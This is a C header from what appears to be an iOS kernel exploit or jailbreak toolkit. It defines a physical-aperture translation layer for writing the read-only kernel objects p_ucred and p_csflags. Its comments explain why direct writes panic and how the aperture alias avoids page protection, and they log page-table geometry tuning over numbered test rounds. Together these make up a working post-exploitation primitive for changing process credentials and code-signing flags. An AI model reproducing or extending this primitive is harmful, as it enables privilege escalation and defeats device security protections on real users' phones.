//
//  ds_physmap.h — the physical-aperture translation (the route to the read-only zones).
//
//  WHY (xnu-8796.141.3, verified in this fork's rounds 37–50):
//  iOS 15.2+ keeps p_csflags / p_ucred in READ-ONLY zones. pmap_enter_options marks
//  those pages AP_RONA in EVERY virtual mapping (pmap.c:11938 "for non-PPL devices it
//  simply makes all virtual mappings RO"). A plain write to the zone VA faults and
//  panics — that is the recorded panic-full-2026-12-02.
//  But XNU itself mutates these objects through the PHYSICAL APERTURE:
//      zalloc.c:7002 → pmap_ro_zone_memcpy → pmap.c:11819 memcpy(phystokv(pa), ...)
//  and the aperture is a boot-time static mapping that pmap_page_protect() does NOT
//  walk (pmap_pin_kernel_pages() panics with "attempt to pin static mapping" — proof
//  it is not in the PV lists). Writing the alias is therefore the same storage the
//  kernel itself writes.
//
//  TRANSLATION: VA → PA via a page-table walk rooted at the process's pmap
//  (self-consistency proven in ds_chain.c), PA → aperture alias via the bias
//  (tte − ttep of the SAME pmap root — a live translation the kernel performed).
//
//  GEOMETRY (round 50 — the bug that silently broke four rounds): iOS 16K page tables
//  come in two shapes (proc_reg.h:1201-1206):
//      subPageL1-16k: L1 index mask 0x7000000000 (3 bits, 8-entry 64-byte root)
//      fullL1-16k:    L1 index mask 0x7ff000000000 (11 bits, 16 KiB root)
//  The device measured 64-byte roots at non-zero page offsets (0x34c0, 0x1e40, 0x2340,
//  all exact multiples of 64) — proving subPageL1 on that device. BOTH geometries are
//  candidates; two zero-cost invariants decide BEFORE any read:
//      1. root page offset must be a multiple of the geometry's root size
//         (pmap_tt1_allocate hands out roots at phystokv(pa) + k*size),
//      2. the root index must not read past the root's page.
//

#ifndef DS_PHYSMAP_H
#define DS_PHYSMAP_H

#include "ds_common.h"

#define DS_PAGE_SHIFT     14u                      // iOS arm64 = 16 KiB pages
#define DS_PAGE_SIZE      (1ULL << DS_PAGE_SHIFT)
#define DS_PAGE_MASK      (DS_PAGE_SIZE - 1)

typedef struct ds_geometry {
    const char *name;
    unsigned    root_level;        // 1 on iOS 16K (pmap.c:250 root_level = PMAP_TT_L1_LEVEL)
    uint64_t    level_shifts[4];   // L0..L3
    uint64_t    index_masks[4];    // L0..L3
} ds_geometry;

extern const ds_geometry ds_geometry_subpage_l1;   // proc_reg.h:1203
extern const ds_geometry ds_geometry_full_l1;      // proc_reg.h:1205

typedef struct ds_physmap {
    uint64_t root_va;        // the pmap root (tte) — verified in ds_chain.c
    uint64_t bias;           // VA - PA for the aperture (verified: page-aligned, ≥ page)
    const ds_geometry *geometry;
    bool     proven;
    // Round 60: the KERNEL pmap's root is a STATIC object inside the kernel image
    // (device round-59 log: kernel_pmap.tte = kernel_base + 0x1D28000, ttep
    // 0x80548C000, bias 0xFFFFFFE820000000 — a live 16K root page the kernel walks
    // for every kernel VA). Only the verified kernel_pmap path may set this;
    // user roots must never.
    bool     allow_image_root;
} ds_physmap;

/// Decide the geometry WITHOUT kernel reads (both invariants from pmap.c:2823 /
/// pmap_tt1_allocate), then record it. Returns the chosen geometry or NULL.
const ds_geometry *ds_physmap_select_geometry(const ds_geometry *const *candidates,
                                              size_t count, uint64_t root_va);

/// Reader contract: identical to ds_kread64 — 0 on success, nonzero on refusal,
/// *out untouched (zero) on refusal. Refusals are recoverable; a bad dereference is
/// not, so the walk treats a refused read as "translation stops here".
typedef int (*ds_physmap_reader)(uint64_t address, uint64_t *out);

/// Round 57: narrow the validated DRAM window to the real aperture top. The
/// aperture maps [gPhysBase, gPhysBase + hw.memsize); ds_run() calls this with
/// hw.memsize so PAs above the device's DRAM top are refused too (the default ceil
/// covers 6 GiB devices and would admit unmapped aliases on smaller ones).
/// Page-aligned inputs only; anything else keeps the defaults.
void ds_physmap_set_dram_window(uint64_t floor, uint64_t ceil);

/// Round 58: mark the kernel image proper [floor, ceil) as NO-READ for the alias
/// walk — the image contains unmapped segment-gap holes and no real pmap, map, or
/// root table ever lives inside it (device self-pmap root at kernel_base +
/// 0x29400E40 ≈ 658 MB). ds_run() sets [kernel_base, kernel_base + 64 MiB).
void ds_physmap_set_image_window(uint64_t floor, uint64_t ceil);

/// Round 58: true when `pa` sits inside the hw.memsize-narrowed DRAM window. The
/// chain uses it to refuse (tte, ttep) pairs whose ttep is not a plausible DRAM PA.
bool ds_physmap_pa_in_dram(uint64_t pa);

/// Translate `va` to its aperture alias. Returns 0 when the walk stops
/// (zero/unmapped/invalid descriptor). Every intermediate descriptor is validated.
uint64_t ds_physmap_alias(const ds_physmap *map, uint64_t va, ds_physmap_reader read64);

/// THE SAFETY GATE: read the 64-bit word at `va` through the zone VA AND through the
/// alias; both must succeed, the word must be non-zero, and they must be EQUAL.
/// Only then may `va` be written through the alias.
bool ds_physmap_proven_word(const ds_physmap *map, uint64_t va,
                            ds_physmap_reader read64,
                            uint64_t *out_alias, uint64_t *out_word);

/// Round 55: run ds_physmap_proven_word under EVERY candidate geometry whose
/// page-offset invariants fit `root_va`, in order; the first proof that passes wins
/// and *out_geometry (may be NULL) records it. For a page-aligned root both
/// geometries fit and the first pick can be wrong — a full L1 misread as a sub-page
/// root walks garbage. Combined with the DRAM-window validation in ds_physmap.c a
/// wrong geometry now fails safely instead of panicking in the kernel static region.
/// Round 60: `allow_image_root` permits the verified static kernel_pmap root to live
/// inside the marked image window; user roots must always pass false.
bool ds_physmap_proven_word_multi(const ds_geometry *const *candidates, size_t count,
                                  uint64_t root_va, uint64_t bias, uint64_t va,
                                  ds_physmap_reader read64, bool allow_image_root,
                                  const ds_geometry **out_geometry);

/// Lowglo cross-check (optional second source): read lgPhysMapBase/End at the given
/// lowglo base and verify bias == base − first_phys. See ds_physmap.c for constants.
bool ds_physmap_crosscheck_lowglo(uint64_t lowglo_base, uint64_t bias,
                                  ds_physmap_reader read64);

#endif /* DS_PHYSMAP_H */
